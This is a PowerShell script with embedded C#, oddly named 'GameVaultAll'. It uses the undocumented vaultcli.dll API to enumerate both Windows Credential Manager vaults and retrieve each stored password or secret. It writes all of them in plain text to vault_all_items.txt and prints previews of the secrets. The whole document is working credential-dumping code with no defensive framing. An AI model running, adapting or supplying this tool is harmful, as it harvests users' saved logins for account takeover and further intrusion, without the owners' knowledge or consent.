$src = @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
public class GameVaultAll {
  [StructLayout(LayoutKind.Sequential, CharSet=CharSet.Unicode)]
  public struct VAULT_ITEM_WIN8 {
    public Guid SchemaId;
    public IntPtr pszCredentialFriendlyName;
    public IntPtr pResourceElement;
    public IntPtr pIdentityElement;
    public IntPtr pAuthenticatorElement;
    public IntPtr pPackageSid;
    public UInt64 LastModified;
    public UInt32 dwFlags;
    public UInt32 dwPropertiesCount;
    public IntPtr pPropertyElements;
  }
  [DllImport("vaultcli.dll")] static extern int VaultOpenVault(ref Guid guid, uint flags, out IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultCloseVault(ref IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultEnumerateItems(IntPtr h, int flags, out int count, out IntPtr items);
  [DllImport("vaultcli.dll")] static extern int VaultGetItem(IntPtr h, ref Guid schemaId, IntPtr pResource, IntPtr pIdentity, IntPtr pPackageSid, IntPtr zero, int arg6, out IntPtr item);
  [DllImport("vaultcli.dll")] static extern int VaultFree(IntPtr p);
  [DllImport("advapi32.dll", CharSet=CharSet.Unicode)] static extern bool ConvertSidToStringSid(IntPtr Sid, out IntPtr StringSid);
  [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr hMem);

  static string Elem(IntPtr e) {
    if (e == IntPtr.Zero) return null;
    int type = Marshal.ReadInt32(e, 8);
    if (type != 7) return "TYPE:" + type;
    IntPtr sp = Marshal.ReadIntPtr(IntPtr.Add(e, 16));
    return sp == IntPtr.Zero ? null : Marshal.PtrToStringUni(sp);
  }
  static string SidStr(IntPtr s) {
    if (s == IntPtr.Zero) return null;
    IntPtr ss;
    if (ConvertSidToStringSid(s, out ss)) {
      string r = Marshal.PtrToStringUni(ss);
      LocalFree(ss);
      return r;
    }
    return null;
  }

  public static string Run() {
    Guid[] vaults = new Guid[] {
      new Guid("4BF4C442-9B8A-41A0-B380-DD4A704DDB28"),
      new Guid("77BC582B-F0A6-4E15-4E80-61736B6F3B29")
    };
    var results = new List<string>();
    foreach (Guid vg0 in vaults) {
      Guid vg = vg0;
      IntPtr h;
      int hr = VaultOpenVault(ref vg, 0, out h);
      if (hr != 0) { results.Add("open fail " + vg.ToString() + " " + hr); continue; }
      foreach (int flag in new int[] { 0, 512 }) {
        int count; IntPtr items;
        hr = VaultEnumerateItems(h, flag, out count, out items);
        results.Add("=== VAULT " + vg + " flags=" + flag + " count=" + count + " ===");
        if (hr != 0) continue;
        int sz = Marshal.SizeOf(typeof(VAULT_ITEM_WIN8));
        for (int i = 0; i < count; i++) {
          IntPtr cur = IntPtr.Add(items, i * sz);
          VAULT_ITEM_WIN8 it = (VAULT_ITEM_WIN8)Marshal.PtrToStructure(cur, typeof(VAULT_ITEM_WIN8));
          string res = Elem(it.pResourceElement) ?? "";
          string idn = Elem(it.pIdentityElement) ?? "";
          string fn = it.pszCredentialFriendlyName != IntPtr.Zero ? Marshal.PtrToStringUni(it.pszCredentialFriendlyName) : "";
          string sid = SidStr(it.pPackageSid) ?? "";
          IntPtr pwItem;
          int hr2 = VaultGetItem(h, ref it.SchemaId, it.pResourceElement, it.pIdentityElement, it.pPackageSid, IntPtr.Zero, 0, out pwItem);
          string cred = null;
          if (hr2 == 0 && pwItem != IntPtr.Zero) {
            VAULT_ITEM_WIN8 pi = (VAULT_ITEM_WIN8)Marshal.PtrToStructure(pwItem, typeof(VAULT_ITEM_WIN8));
            cred = Elem(pi.pAuthenticatorElement);
            VaultFree(pwItem);
          }
          results.Add("IDX=" + i + " FLAG=" + flag + " SCHEMA=" + it.SchemaId + " FN=" + fn + " SID=" + sid + " RES=" + res + " ID=" + idn + " HR2=" + hr2.ToString("x8") + " CREDLEN=" + (cred == null ? -1 : cred.Length));
          results.Add("CRED=" + (cred ?? ""));
        }
      }
      VaultCloseVault(ref h);
    }
    return string.Join("\n", results);
  }
}
'@
Add-Type -TypeDefinition $src
$out = [GameVaultAll]::Run()
$out | Out-File -Encoding utf8 vault_all_items.txt
$lines = $out -split "`n"
for ($i = 0; $i -lt $lines.Count; $i++) {
  if ($lines[$i] -like 'IDX=*' -or $lines[$i] -like '===*') {
    $meta = $lines[$i]
    $clen = -1
    if ($meta -match 'CREDLEN=(-?\d+)') { $clen = [int]$Matches[1] }
    $summary = $meta
    if ($clen -gt 0 -and ($i + 1) -lt $lines.Count) {
      $c = $lines[$i+1].Substring(5).Trim()
      $isB64 = $c -match '^[A-Za-z0-9+/=\r\n]+$' -and ($c.Length % 4 -eq 0)
      $summary += " B64LIKE=$isB64"
      if ($isB64) {
        try {
          $dec = [Convert]::FromBase64String($c)
          $summary += " DECODED_LEN=" + $dec.Length + " HEAD=" + ([BitConverter]::ToString($dec[0..([Math]::Min(15, $dec.Length-1))]))
        } catch {}
      } else {
        $preview = $c.Substring(0, [Math]::Min(60, $c.Length))
        $summary += " RAW_PREFIX=" + $preview
      }
    }
    $summary
  }
}
